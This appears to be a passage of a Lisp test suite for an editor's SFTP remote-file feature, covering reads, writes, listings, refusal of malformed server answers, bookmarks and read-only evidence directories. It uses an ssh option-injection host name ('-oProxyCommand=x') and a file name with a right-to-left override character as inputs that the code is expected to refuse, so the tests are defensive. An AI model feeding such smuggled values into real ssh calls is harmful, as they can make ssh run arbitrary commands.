;;;; test/remote-files.lisp --- Files on another machine, through SFTP.
;;;; Copyright (C) 2026 Michael A Jones.  GPL-3.0-or-later; see LICENSE.
;;;;
;;;; The toolbox the tests run in has no ssh server, so ssh is played by a
;;;; script of the test's own: it writes the arguments it is given to a log
;;;; and runs OpenSSH's sftp-server, the program sshd runs for the sftp
;;;; subsystem, on its standard input and output, or says what a hostile
;;;; server would.

(in-package #:tuatara.tests)

(define-test remote-files
  :description "Files on another machine are read, written and listed through SFTP, version 3, with ssh run as
the system has it and nothing forwarded; whatever a server answers that breaks the protocol, or not in time,
ends that connection and fails the work in hand, and nothing a server says is run here.")

(defun sftp-server-program ()
  "OpenSSH's sftp-server, here or on the machine the toolbox runs on; NIL when neither has it."
  (find-if (lambda (path) (probe-file path))
           '("/usr/libexec/openssh/sftp-server" "/usr/lib/openssh/sftp-server"
             "/run/host/usr/libexec/openssh/sftp-server" "/run/host/usr/lib/openssh/sftp-server")))

(defmacro with-stand-in-sftp ((dir log &key answers machine before) &body body)
  "Run BODY with DIR bound to a new test directory, the files \"there\", and
*SSH-PROGRAM* set, for every thread, to a stand-in for ssh that writes its
arguments in LOG, a file in DIR, and runs sftp-server with a umask of 077 in
the home directory of the tests, as a server does in the account's (BEFORE may
go elsewhere), or with ANSWERS, octets, writes them and waits; every
connection closed after, and the program set back. Asked what it makes of a
host (ssh -G), it says the host is the machine MACHINE, else the host as
named, for the user written before an @ in it, else me: kept a minute, so a
test naming MACHINE names hosts of its own. BEFORE, shell lines, run before it
serves, $own the log it is told to keep (-E), where a real ssh writes its own
words, and it then says it is OpenSSH 9.9, as one able to ask questions
\(SSH-ASKING); without them, a command asked for in place of SFTP is run by the
shell, as sha256sum there is (SERVER-SUM)."
  (let ((answers-file (gensym)) (old (gensym)))
    `(with-test-directory (,dir)
       (let* ((,log (namestring (merge-pathnames "ssh.log" ,dir)))
              (,answers-file (namestring (merge-pathnames "answers" ,dir)))
              (,old tuatara.defaults::*ssh-program*))
         (when ,answers
           (with-open-file (out ,answers-file :direction :output :element-type '(unsigned-byte 8))
             (write-sequence ,answers out)))
         (unwind-protect
              (progn
                (setf tuatara.defaults::*ssh-program*
                      (put-program (merge-pathnames "ssh" ,dir)
                                   (format nil "#!/bin/sh~%~:[~;if [ \"$1\" = -V ]; then echo OpenSSH_9.9p1 >&2; exit 0; fi~%~]if [ \"$1\" = -G ]; then ~
                                                case \"$3\" in *@*) u=\"${3%%@*}\";; *) u=me;; esac; ~
                                                printf 'hostname %s\\nport 22\\nuser %s\\n' ~:[\"$3\"~;'~:*~a'~] \"$u\"; ~
                                                exit 0; fi~%~
                                                own=/dev/stderr; for a do ~
                                                [ \"$last\" = -E ] && own=\"$a\"; last=\"$a\"; done~%~
                                                ~:[~
                                                case \"$last\" in sftp) ;; *) exec sh -c \"$last\";; esac~%~;~]~
                                                printf '%s\\n' \"$@\" > '~a'~%cd || exit~%~@[~a~%~]umask 077~%~:[exec '~a'~;cat '~a'; ~
                                                exec sleep 60~]~%"
                                           ,before ,machine ,before ,log ,before ,answers
                                           (if ,answers ,answers-file (sftp-server-program)))))
                ,@body)
           (tuatara.defaults::close-remote-links)
           (setf tuatara.defaults::*ssh-program* ,old))))))

(defun server-octets (&rest packets)
  "The octets a server sends as PACKETS, each (KIND . FIELDS) as SFTP-PUT
writes fields, an integer first being the request's number."
  (let ((box (tuatara.frontend:make-outbox)))
    (dolist (packet packets)
      (let ((at (tuatara.frontend:outbox-fill box)))
        (tuatara.frontend:put-number box 0 4 :big-endian t)
        (tuatara.frontend:put-number box (second (assoc (first packet) tuatara.defaults::*sftp-types*)) 1 :big-endian t)
        (dolist (field (rest packet))
          (if (and (consp field) (eq (first field) :raw))
              (tuatara.frontend:put-octets box (coerce (second field) 'tuatara.text:octets))
              (tuatara.defaults::sftp-put box field)))
        (tuatara.text:octets-put-integer (tuatara.frontend:outbox-octets box) (- (tuatara.frontend:outbox-fill box) at 4)
                                       4 :at at :big-endian t)))
    (subseq (tuatara.frontend:outbox-octets box) 0 (tuatara.frontend:outbox-fill box))))

(defun remote-failure (function)
  "What the FILE-SYSTEM-ERROR FUNCTION signals says, or :NONE when it signals none."
  (handler-case (progn (funcall function) :none)
    (tuatara.io:file-system-error (condition) (princ-to-string condition))))

(define-test (remote-files sftp-reads-writes-and-lists)
  ;; against OpenSSH's own server: attributes, a directory listed, a file of many pieces read whole, written
  ;; beside and renamed over, refused when it changed, a file taken away; ssh given the system's options
  (let ((server (sftp-server-program)))
    (if (null server)
        (skip "no sftp-server here" (true nil))
        (with-stand-in-sftp (dir log)
          (let* ((there (namestring dir))
                 (octets (let ((state (sb-ext:seed-random-state 7)))
                           (coerce (loop repeat 300001 collect (random 256 state)) 'tuatara.text:octets)))
                 (copy (merge-pathnames "copy" dir)))
            (alexandria:write-byte-vector-into-file octets (merge-pathnames "big.bin" dir))
            (put-file (merge-pathnames "a.txt" dir) (format nil "hello~%"))
            (ensure-directories-exist (merge-pathnames "sub/" dir))
            (is = 6 (getf (tuatara.defaults::remote-attributes "box" (concatenate 'string there "a.txt")) :size))
            (false (tuatara.defaults::remote-attributes "box" (concatenate 'string there "none")))
            (is equal '("a.txt" "big.bin" "ssh" "ssh.log" "sub")
                (sort (mapcar #'car (tuatara.defaults::remote-listing "box" there)) #'string<))
            (is eq :directory (tuatara.defaults::remote-kind
                               (cdr (assoc "sub" (tuatara.defaults::remote-listing "box" there) :test #'string=))))
            (is string=
                (string-right-trim "/" there)
                (tuatara.defaults::remote-real-path "box" (concatenate 'string there "sub/..")))
            ;; read whole into a file here
            (let ((fd (tuatara.io:create-free-file there (constantly "copy"))))
              (unwind-protect
                   (is = 300001 (getf (tuatara.defaults::remote-download "box" (concatenate 'string there "big.bin") fd)
                                      :size))
                (sb-posix:close fd)))
            (is equalp octets (alexandria:read-file-into-byte-vector copy))
            ;; written beside, renamed over; refused when the file there is not as expected
            (let ((fd (sb-posix:open (namestring copy) sb-posix:o-rdonly))
                  (target (concatenate 'string there "a.txt")))
              (unwind-protect
                   (progn
                     (is string= (format nil "Could not write /ssh:box:~a: changed meanwhile" target)
                         (remote-failure (lambda () (tuatara.defaults::remote-upload "box" target fd 10
                                                                                     :expected (constantly "changed meanwhile")))))
                     (is = 6 (length (file-text target)))
                     (is = 1000 (getf (tuatara.defaults::remote-upload "box" target fd 1000 :expected (constantly nil))
                                      :size))
                     (is equalp (subseq octets 0 1000) (alexandria:read-file-into-byte-vector target)))
                (sb-posix:close fd)))
            (is equal '("a.txt" "big.bin" "copy" "ssh" "ssh.log" "sub")
                (sort (mapcar #'car (tuatara.defaults::remote-listing "box" there)) #'string<)
                "no file left beside")
            (tuatara.defaults::remote-change "box" :remove (concatenate 'string there "copy"))
            (false (probe-file copy))
            (true (search "there is no such file"
                          (remote-failure (lambda () (tuatara.defaults::remote-change "box" :remove (concatenate 'string there "copy"))))))
            (is = 0 (tuatara.defaults::sftp-link-waiting (tuatara.defaults::sftp-link "box")) "the connection kept")
            (let ((arguments (uiop:read-file-lines log)))
              (dolist (option '("BatchMode=yes" "StrictHostKeyChecking=yes" "ForwardAgent=no" "ForwardX11=no"
                                "PermitLocalCommand=no" "ClearAllForwardings=yes" "ForkAfterAuthentication=no"
                                "Tunnel=no" "StdinNull=no"))
                (true (member option arguments :test #'string=) "~a" option))
              (is equal '("-s" "--" "box" "sftp") (last arguments 4))))))))

(define-test (remote-files sftp-host-refused)
  ;; a host ssh could read as an option is refused before anything runs
  (with-stand-in-sftp (dir log)
    (true (search "cannot name a machine for ssh"
                  (remote-failure (lambda () (tuatara.defaults::remote-attributes "-oProxyCommand=x" "/")))))
    (false (probe-file log))))

(define-test (remote-files sftp-refuses-hostile-answers)
  ;; each answer breaking the protocol, or none in time, ends the connection and fails the work, saying so
  (let ((version '(:version 3)))
    (flet ((failure (answers function)
             (with-stand-in-sftp (dir log :answers answers)
               (prog1 (remote-failure function)
                 (false (tuatara.defaults::sftp-link-fd (tuatara.defaults::sftp-link "box")) "the connection closed")))))
      (dolist (case (list
                     ;; a packet past the bound, an answer to no request, a kind no server sends
                     (list (server-octets version '(:status (:raw #(0 0 0)))) "broke the protocol")
                     (list (concatenate 'tuatara.text:octets (server-octets version) #(0 255 0 0 104)) "packet of")
                     (list (server-octets version '(:attrs 9 0)) "not asked")
                     (list (server-octets version '(:open 1)) "no server sends")
                     ;; attributes with flags the protocol lacks, names past what the packet holds
                     (list (server-octets version '(:attrs 1 #x10)) "flags")
                     (list (server-octets version '(:name 1 1000)) "more than the packet holds")
                     ;; another version, and no answer at all
                     (list (server-octets '(:version 4)) "version 4")
                     (list (server-octets version) "did not answer within 1 second")))
        (destructuring-bind (answers words) case
          (let ((tuatara-user:*remote-seconds* 1))
            (let ((said (failure answers (lambda () (tuatara.defaults::remote-attributes "box" "/x")))))
              (true (search words said) "~s for ~s" said words)))))
      ;; data longer than was asked for
      (let ((tuatara-user:*remote-seconds* 1))
        (with-test-directory (here)
          (let ((fd (tuatara.io:create-free-file (namestring here) (constantly "copy"))))
            (unwind-protect
                 (true (search "where at most"
                               (failure (server-octets version
                                                       '(:handle 1 "h")
                                                       '(:attrs 2 (:raw #(0 0 0 5 0 0 0 0 0 0 0 4 0 0 #o201 #o244)))
                                                       '(:data 3 "longer than four"))
                                        (lambda () (tuatara.defaults::remote-download "box" "/x" fd)))))
              (sb-posix:close fd))))))))

(defparameter *refusing-write-proxy*
  "import os, select, struct, subprocess, sys
server = subprocess.Popen([sys.argv[1]], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
asked, failed = b'', False
while True:
    ready = select.select([0, server.stdout], [], [])[0]
    if 0 in ready:
        data = os.read(0, 65536)
        if not data:
            break
        asked += data
        while len(asked) >= 4 and len(asked) >= 4 + struct.unpack('>I', asked[:4])[0]:
            end = 4 + struct.unpack('>I', asked[:4])[0]
            packet, asked = asked[:end], asked[end:]
            if packet[4] == 6 and not failed:
                failed = True
                os.write(1, struct.pack('>IBII', 17, 101, struct.unpack('>I', packet[5:9])[0], 4) + bytes(8))
            else:
                server.stdin.write(packet)
                server.stdin.flush()
    if server.stdout in ready:
        data = os.read(server.stdout.fileno(), 65536)
        if not data:
            break
        if not failed:
            os.write(1, data)
"
  "A server between the client and sftp-server that answers the first write
with a failure and nothing after it, the other writes sent on unanswered.")

(define-test (remote-files failed-write-leaves-nothing-beside)
  ;; a write refused with others still unanswered leaves no new file beside the one there: it is taken away over
  ;; a new connection
  (let ((server (sftp-server-program)) (python (tuatara.io:find-program "python3")))
    (if (not (and server python))
        (skip "no sftp-server or python3 here" (true nil))
        (with-stand-in-sftp (dir log)
          (let* ((there (namestring dir))
                 (target (concatenate 'string there "kept.txt"))
                 (local (concatenate 'string there "local"))
                 (proxy (put-file (merge-pathnames "proxy.py" dir) *refusing-write-proxy*)))
            (put-file target "as it was")
            (alexandria:write-byte-vector-into-file (make-array 300000 :element-type '(unsigned-byte 8)
                                                                       :initial-element 65)
                                                    local)
            ;; the first connection refuses a write; the next is the server as it is
            (setf tuatara.defaults::*ssh-program*
                  (put-program (merge-pathnames "ssh2" dir)
                               (format nil "#!/bin/sh~%[ \"$1\" = -G ] && exec \"${0%/*}/ssh\" \"$@\"~%~
                                            if [ -e '~amore' ]; then exec '~a'; fi~%: > '~amore'~%~
                                            exec '~a' '~a' '~a'~%"
                                       there server there python (namestring proxy) server)))
            (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
              (unwind-protect
                   (true (search "the server failed"
                                 (remote-failure (lambda () (tuatara.defaults::remote-upload "box" target fd 300000
                                                                                             :expected (constantly nil))))))
                (sb-posix:close fd)))
            (true (probe-file (concatenate 'string there "more")) "a second connection was made")
            (is string= "as it was" (file-text target))
            (is equal '() (remove-if-not (lambda (name) (uiop:string-prefix-p ".kept.txt." name))
                                         (mapcar #'file-namestring (uiop:directory-files dir)))
                "no new file left beside"))))))

(define-test (remote-files new-file-taken-away-when-its-answer-is-lost)
  ;; the server made the new file beside the one there, but its answer was lost: the new file is taken away all
  ;; the same, the file there left as it was
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (target (concatenate 'string there "kept.txt"))
               (local (concatenate 'string there "local")))
          (put-file target "as it was")
          (put-file local "new text")
          (sb-int:encapsulate 'tuatara.defaults::sftp-handle 'answer-lost
                              (lambda (function link kind fields path operation)
                                (let ((handle (funcall function link kind fields path operation)))
                                  (if (and (eq kind :open) (search "/.kept.txt." path))
                                      (tuatara.frontend:malformed "the answer lost")
                                      handle))))
          (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
            (unwind-protect
                 (true (remote-failure (lambda () (tuatara.defaults::remote-upload "box" target fd 8
                                                                                   :expected (constantly nil)))))
              (sb-int:unencapsulate 'tuatara.defaults::sftp-handle 'answer-lost)
              (sb-posix:close fd)))
          (is string= "as it was" (file-text target))
          (is equal '() (remove-if-not (lambda (name) (uiop:string-prefix-p ".kept.txt." name))
                                       (mapcar #'file-namestring (uiop:directory-files dir)))
              "no new file left beside")
          (tuatara.defaults::close-remote-links)))))

;;; Visiting, saving and reading again

(defun remote-session (&rest steps)
  "Run an editor session on STEPS (AUTO-SAVE-SESSION), no modal keys; the frontend."
  (let ((tuatara-user:*modal-editing* nil))
    (auto-save-session steps :width 120 :height 20)))

(defun remote-buffer-of (name)
  "The live buffer visiting a copy of the file NAME on another machine, or NIL."
  (multiple-value-bind (host path) (tuatara.defaults::remote-name-parts name)
    (let ((buffer (tuatara.defaults::remote-buffer host path)))
      (and buffer (tuatara.defaults::buffer-remote buffer) buffer))))

(defun kill-remote-buffers ()
  "Kill every buffer visiting a copy of a file on another machine, or reading one."
  (dolist (buffer (copy-list tuatara.buffer:*buffers*))
    (when (or (tuatara.defaults::buffer-remote buffer) (tuatara.buffer:buffer-local buffer :remote-reading))
      (tuatara.buffer:kill-buffer buffer))))

(defun visit-keys (name)
  "The keys visiting NAME with C-x C-f, the path offered first taken away."
  (format nil "C-x C-f C-a C-k ~a RET" (typed-keys name)))

(define-test (remote-files names-read)
  ;; /ssh:HOST:PATH, its path worked out by its words; a host ssh could take for an option refused
  (is string= "/etc/hosts" (tuatara.defaults::remote-path-normal "/etc//./x/../hosts"))
  (is string= "/" (tuatara.defaults::remote-path-normal "/../.."))
  (is string= "notes/a.org" (tuatara.defaults::remote-path-normal "~/notes/a.org"))
  (is string= "" (tuatara.defaults::remote-path-normal "~"))
  (is string= "/srv/" (tuatara.defaults::remote-path-normal "/srv/x/../"))
  (is equal '("me@box" "/etc/hosts")
      (multiple-value-list (tuatara.defaults::remote-name-parts "/ssh:me@box:/etc/hosts")))
  (false (tuatara.defaults::remote-name-p "/ssh-notes/a"))
  (true (tuatara.defaults::remote-name-p "/ssh:box:"))
  (fail (tuatara.defaults::remote-name-parts "/ssh:-oProxyCommand=x:/etc/hosts") 'tuatara.runtime:refusal)
  (is string= "/ssh:box:" (tuatara.defaults::input-directory "/ssh:box:not"))
  (is string= "/ssh:box:/etc/" (tuatara.defaults::input-directory "/ssh:box:/etc/ho"))
  (is string= "/ssh:box:hosts" (tuatara.defaults::resolve-file-input "/ssh:box:ho" "hosts"))
  ;; an entry chosen is within the directory typed, whatever it holds
  (is string= "/ssh:box:/etc/a/b" (tuatara.defaults::resolve-file-input "/ssh:box:/etc/ho" "a/b"))
  (is string= "/tmp/x//etc/passwd" (tuatara.defaults::resolve-file-input "/tmp/x/p" "/etc/passwd")))

(define-test (remote-files visited-saved-and-read-again)
  ;; C-x C-f reads the file into a private copy, the buffer named after it and standing in its directory there;
  ;; a save writes it there; revert reads it from there; the copy stays in the cache once the buffer is killed
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "notes.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "first" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 "M->" (typed-keys " more") "C-x C-s"
                                 (list :until (lambda () (string= "first more" (file-text file)))))
                 (let* ((buffer (remote-buffer-of name))
                        (copy (tuatara.io:native (tuatara.buffer:buffer-file buffer))))
                   (is string= "notes.txt" (tuatara.buffer:buffer-name buffer))
                   (is string= (format nil "/ssh:box:~a" there) (tuatara.command:buffer-directory buffer))
                   (is = #o600 (logand #o777 (sb-posix:stat-mode (sb-posix:stat copy))))
                   (true (search "/remote/" copy))
                   (false (tuatara.buffer:buffer-modified-p buffer))
                   (is equal '("first more") (list (file-text file)))
                   ;; changed there, read again from there
                   (alexandria:write-string-into-file "second text" file :if-exists :supersede)
                   (remote-session (format nil "C-x b ~a RET" (typed-keys "notes.txt"))
                                   (format nil "M-x ~a RET" (typed-keys "revert-buffer"))
                                   (list :until (lambda ()
                                                  (string= "second text" (tuatara.buffer:buffer-string buffer)))))
                   (is string= "second text" (tuatara.buffer:buffer-string buffer))
                   (tuatara.buffer:kill-buffer buffer)
                   (true (probe-file copy) "the copy kept in the cache")
                   (false (tuatara.defaults::cache-directory-in-use-p (tuatara.io:parent-path copy))
                          "no longer in use")))
            (kill-remote-buffers))))))

(define-test (remote-files read-again-of-a-directory-says-so)
  ;; a file there replaced by a directory is said to be a directory when read again, not to be gone
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "notes.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "first" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (delete-file file)
                 (ensure-directories-exist (concatenate 'string file "/"))
                 (flet ((said () (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                   (remote-session (format nil "C-x b ~a RET" (typed-keys "notes.txt"))
                                   (format nil "M-x ~a RET" (typed-keys "revert-buffer"))
                                   (list :until (lambda () (search "is a directory on the server now" (said)))))
                   (true (search "is a directory on the server now" (said)) "~a" (said))))
            (kill-remote-buffers))))))

(define-test (remote-files bookmark-connects-again)
  ;; a bookmark of a file or directory on another machine is gone to with no buffer of it open and its
  ;; connection closed: connected again, the file read and point put where it was kept, the directory listed;
  ;; the bookmark manager calls it remote without connecting
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "notes.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (folder (tuatara.defaults::remote-directory-name (concatenate 'string "/ssh:box:" there))))
          (alexandria:write-string-into-file (format nil "one~%two~%three~%") file)
          (flet ((keep (bookmark path offset context)
                   (tuatara.defaults::state-list-put
                    tuatara.defaults::*bookmarks*
                    (list (tuatara.defaults::make-bookmark
                           bookmark (tuatara.defaults::make-file-place path offset context nil) '()))))
                 (folder-list ()
                   (find-if (lambda (buffer)
                              (and (tuatara.defaults::rimu-list-p buffer)
                                   (equal folder (tuatara.defaults::rimu-list-directory buffer))))
                            tuatara.buffer:*buffers*)))
            (unwind-protect
                 (progn
                   (keep "far" name 5 (format nil "wo~%three~%"))
                   (keep "far-dir" folder 0 "")
                   (is string= "remote" (tuatara.defaults::file-place-kind name))
                   (false (probe-file log) "nothing connected to for the kind")
                   (remote-session (format nil "C-x m b ~a RET" (typed-keys "far"))
                                   (list :until (lambda () (remote-buffer-of name))))
                   (let ((buffer (remote-buffer-of name)))
                     (true buffer)
                     (is = 5 (tuatara.buffer:buffer-point buffer)))
                   (kill-remote-buffers)
                   (tuatara.defaults::close-remote-links)
                   (remote-session (format nil "C-x m b ~a RET" (typed-keys "far-dir"))
                                   (list :until #'folder-list))
                   (true (folder-list)))
              (kill-remote-buffers)
              (let ((list (folder-list))) (when list (tuatara.buffer:kill-buffer list)))
              (dolist (bookmark (tuatara.defaults::bookmark-names))
                (tuatara.defaults::state-list-drop tuatara.defaults::*bookmarks* (list bookmark)))))))))

(define-test (remote-files places-keep-the-remote-name)
  ;; a bookmark or a register of a place in a file on another machine keeps its /ssh: name, not the cache copy's;
  ;; the buffer list names that file the same way
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "notes.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (tuatara.defaults::*bookmark-set-asks-categories* nil))
          (alexandria:write-string-into-file (format nil "one~%two~%") file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 "C-n" "C-x m m RET" "C-x r p q")
                 (let ((bookmark (tuatara.defaults::find-bookmark "notes.txt"))
                       (register (gethash #\q tuatara.defaults::*registers*)))
                   (true bookmark)
                   (is string= name (tuatara.defaults::file-place-path (tuatara.defaults::bookmark-place bookmark)))
                   (is = 4 (tuatara.defaults::file-place-offset (tuatara.defaults::bookmark-place bookmark)))
                   (is string= name (tuatara.defaults::file-place-path
                                     (tuatara.defaults::register-place-place
                                      (tuatara.defaults::register-value register))))
                   (is string= name (tuatara.defaults::buffer-listed-file (remote-buffer-of name)))))
            (kill-remote-buffers)
            (remhash #\q tuatara.defaults::*registers*)
            (tuatara.defaults::state-list-drop tuatara.defaults::*bookmarks* (list "notes.txt")))))))

(define-test (remote-files save-refused-when-changed-there)
  ;; a file changed on the server since it was read is not written over: the buffer stays modified
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "conf"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "one" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 ;; changed there meanwhile
                                 (list :until (lambda ()
                                                (alexandria:write-string-into-file "changed elsewhere" file
                                                                                   :if-exists :supersede)
                                                t))
                                 "M->" (typed-keys "!") "C-x C-s"
                                 (list :until (lambda () (search "is not written there" (messages-since-step)))))
                 (is string= "changed elsewhere" (file-text file))
                 (true (tuatara.buffer:buffer-modified-p (remote-buffer-of name)))
                 (true (search "changed on the server"
                               (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))))
            (kill-remote-buffers))))))

(define-test (remote-files new-file-made-there)
  ;; a name not there yet is an empty buffer whose save makes the file there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "new.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 (typed-keys "made") "C-x C-s" (list :until (lambda () (probe-file file))))
                 (true (tuatara.runtime:wait-until (lambda () (equal "made" (ignore-errors (file-text file)))) 10))
                 (is equal "made" (file-text file)))
            (kill-remote-buffers))))))

(define-test (remote-files shown-when-started-with-it)
  ;; a file on another machine the editor is started with is in the window once read, not the buffer that said it
  ;; was being read, also when it is read before the window is made (no key waiting, as at a real start)
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "started.log"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "read at start" file)
          (unwind-protect
               (multiple-value-bind (f editor)
                   (let ((tuatara.defaults::*give-way-after* 10) (tuatara.defaults::*save-wait* 10))
                     (session-from-arguments (list name) :directory dir :until (lambda () (remote-buffer-of name))))
                 (declare (ignore f))
                 (let ((shown (shown-buffer editor)))
                   (true (tuatara.buffer:live-buffer-p shown) "~a" (tuatara.buffer:buffer-name shown))
                   (is eq (remote-buffer-of name) shown)))
            (kill-remote-buffers))))))

(define-test (remote-files evidence-server-read-only)
  ;; a directory there named in *evidence-directories* opens safely and is never written
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "seized.log"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "kept" file)
          (with-evidence-directories ((list (format nil "/ssh:box:~a" (namestring dir))))
            (unwind-protect
                 (progn
                   ;; a visit that fails once its copy is read leaves no buffer of it, and the next makes its own
                   (let ((made '()))
                     (sb-int:encapsulate 'tuatara.defaults::use-cache-directory 'failing
                                         (lambda (original directory user)
                                           ;; the buffer the visit began in uses the entry too, before the copy's
                                           (when (tuatara.buffer:buffer-file user)
                                             (push user made)
                                             (error "No room for it."))
                                           (funcall original directory user)))
                     (unwind-protect
                          (remote-session (visit-keys name) (list :until (lambda () made)) (list :wait 0.3))
                       (sb-int:unencapsulate 'tuatara.defaults::use-cache-directory 'failing))
                     (true made)
                     (false (find-if #'tuatara.buffer:live-buffer-p made))
                     (kill-remote-buffers))
                   (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                   (let ((buffer (remote-buffer-of name)))
                     (true (tuatara.io:safe-visit-p buffer))
                     (true (tuatara.defaults::remote-file-evidence (tuatara.defaults::buffer-remote buffer)))
                     (true (tuatara.defaults::remote-save-refusal buffer))
                     (setf (tuatara.buffer:buffer-read-only-p buffer) nil)
                     (remote-session (format nil "C-x b ~a RET M->" (typed-keys "seized.log"))
                                     (typed-keys "x") "C-x C-s"
                                     (list :wait 0.3))
                     (is string= "kept" (file-text file))))
              (kill-remote-buffers)))))))

(define-test (remote-files names-completed-from-the-server)
  ;; the directory there is listed as C-x C-f's candidates; a name that would not show as it is is left out
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (alexandria:write-string-into-file "x" (concatenate 'string there "alpha-file.txt"))
          (alexandria:write-string-into-file "x"
                                             (concatenate 'string there (format nil "evil~cname" (code-char #x202E))))
          (let ((names (mapcar #'tuatara.command:candidate-string
                               (tuatara.defaults::remote-candidates (concatenate 'string "/ssh:box:" there)))))
            (true (member "alpha-file.txt" names :test #'string=))
            (false (find-if (lambda (n) (search "evil" n)) names)))
          (let ((f (remote-session "C-x C-f" "C-a C-k" (typed-keys (concatenate 'string "/ssh:box:" there))
                                   (list :until (lambda ()
                                                  (tuatara.frontend.fake:fake-frame-showing
                                                   (tuatara.command:editor-frontend tuatara.command:*editor*)
                                                   "alpha-file.txt")))
                                   "C-g")))
            (true (tuatara.frontend.fake:fake-frame-showing f "alpha-file.txt")))))))

(define-test (remote-files copies-kept-from-tools)
  ;; no language server, git or auto-save looks at a copy; the settings a file names for itself and the
  ;; shared parser only for a trusted server
  (false (member 'tuatara.defaults::auto-save-visited (tuatara.defaults::remote-find-file-functions t)))
  (false (member 'tuatara.lsp::lsp-visit (tuatara.defaults::remote-find-file-functions t)))
  (false (member 'tuatara.defaults::take-file-local-settings (tuatara.defaults::remote-find-file-functions nil)))
  (let ((buffer (tuatara.buffer:make-buffer "copy-test")))
    (unwind-protect
         (let ((remote (tuatara.defaults::make-remote-file "box" "/a.py")))
           (setf (tuatara.buffer:buffer-local buffer :remote-file) remote)
           (true (tuatara.lsp::outside-program-refusal buffer))
           (false (tuatara.syntax:host-trusted-text-p tuatara.runtime:*host* buffer))
           (setf (tuatara.defaults::remote-file-trusted remote) t)
           (true (tuatara.syntax:host-trusted-text-p tuatara.runtime:*host* buffer))
           (false (tuatara.defaults::session-entry buffer)))
      (tuatara.buffer:kill-buffer buffer))))

;;; The copy of a file there named as the file there

(defmacro with-copy-of-remote-file ((buffer copy &key (name "notes.txt") repository) &body body)
  "Run BODY with BUFFER visiting COPY, a file NAME in a test directory (a git
repository's top with REPOSITORY), made the copy of /srv/NAME on the machine
box as a visit there makes it."
  (let ((dir (gensym "DIR")))
    `(with-test-directory (,dir)
       (when ,repository (ensure-directories-exist (merge-pathnames ".git/" ,dir)))
       (let* ((,copy (namestring (merge-pathnames ,name ,dir)))
              (,buffer (progn (alexandria:write-string-into-file (format nil "first line~%") ,copy)
                              (tuatara.io:visit-file ,copy))))
         (setf (tuatara.buffer:buffer-local ,buffer :remote-file)
               (tuatara.defaults::make-remote-file "box" (concatenate 'string "/srv/" ,name))
               (tuatara.defaults::buffer-given-directory ,buffer) "/ssh:box:/srv/")
         ,@body))))

(define-test (remote-files saved-together-and-sent)
  ;; two files there with an entry gone from one to the other, saved together here: both are sent there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((files (loop for name in '("one.org" "two.org")
                            collect (namestring (put-file (merge-pathnames name dir) (format nil "* ~a~%" name)))))
               (names (loop for file in files collect (concatenate 'string "/ssh:box:" file))))
          (unwind-protect
               (progn
                 (remote-session (visit-keys (first names)) (list :until (lambda () (remote-buffer-of (first names))))
                                 (visit-keys (second names)) (list :until (lambda () (remote-buffer-of (second names))))
                                 (lambda ()
                                   (let ((buffers (mapcar #'remote-buffer-of names)))
                                     (dolist (buffer buffers)
                                       (tuatara.buffer:buffer-insert buffer 0 (format nil "new~%")))
                                     (true (tuatara.defaults::save-buffers-together buffers))))
                                 (list :until (lambda ()
                                                (and (null tuatara.runtime:*jobs*)
                                                     (every (lambda (file)
                                                              (search "new" (alexandria:read-file-into-string file)))
                                                            files)))))
                 (is equal (list (format nil "new~%* one.org~%") (format nil "new~%* two.org~%"))
                     (mapcar #'alexandria:read-file-into-string files))
                 (false (some (lambda (name) (tuatara.buffer:buffer-modified-p (remote-buffer-of name))) names)))
            (kill-remote-buffers))))))

(defun call-with-slow-sending (seconds function)
  "Call FUNCTION, no arguments, with a visited file of another machine in a session, \"first\"
there and \" more\" typed after it, given its buffer and its native name there, while sending
it there takes SECONDS longer."
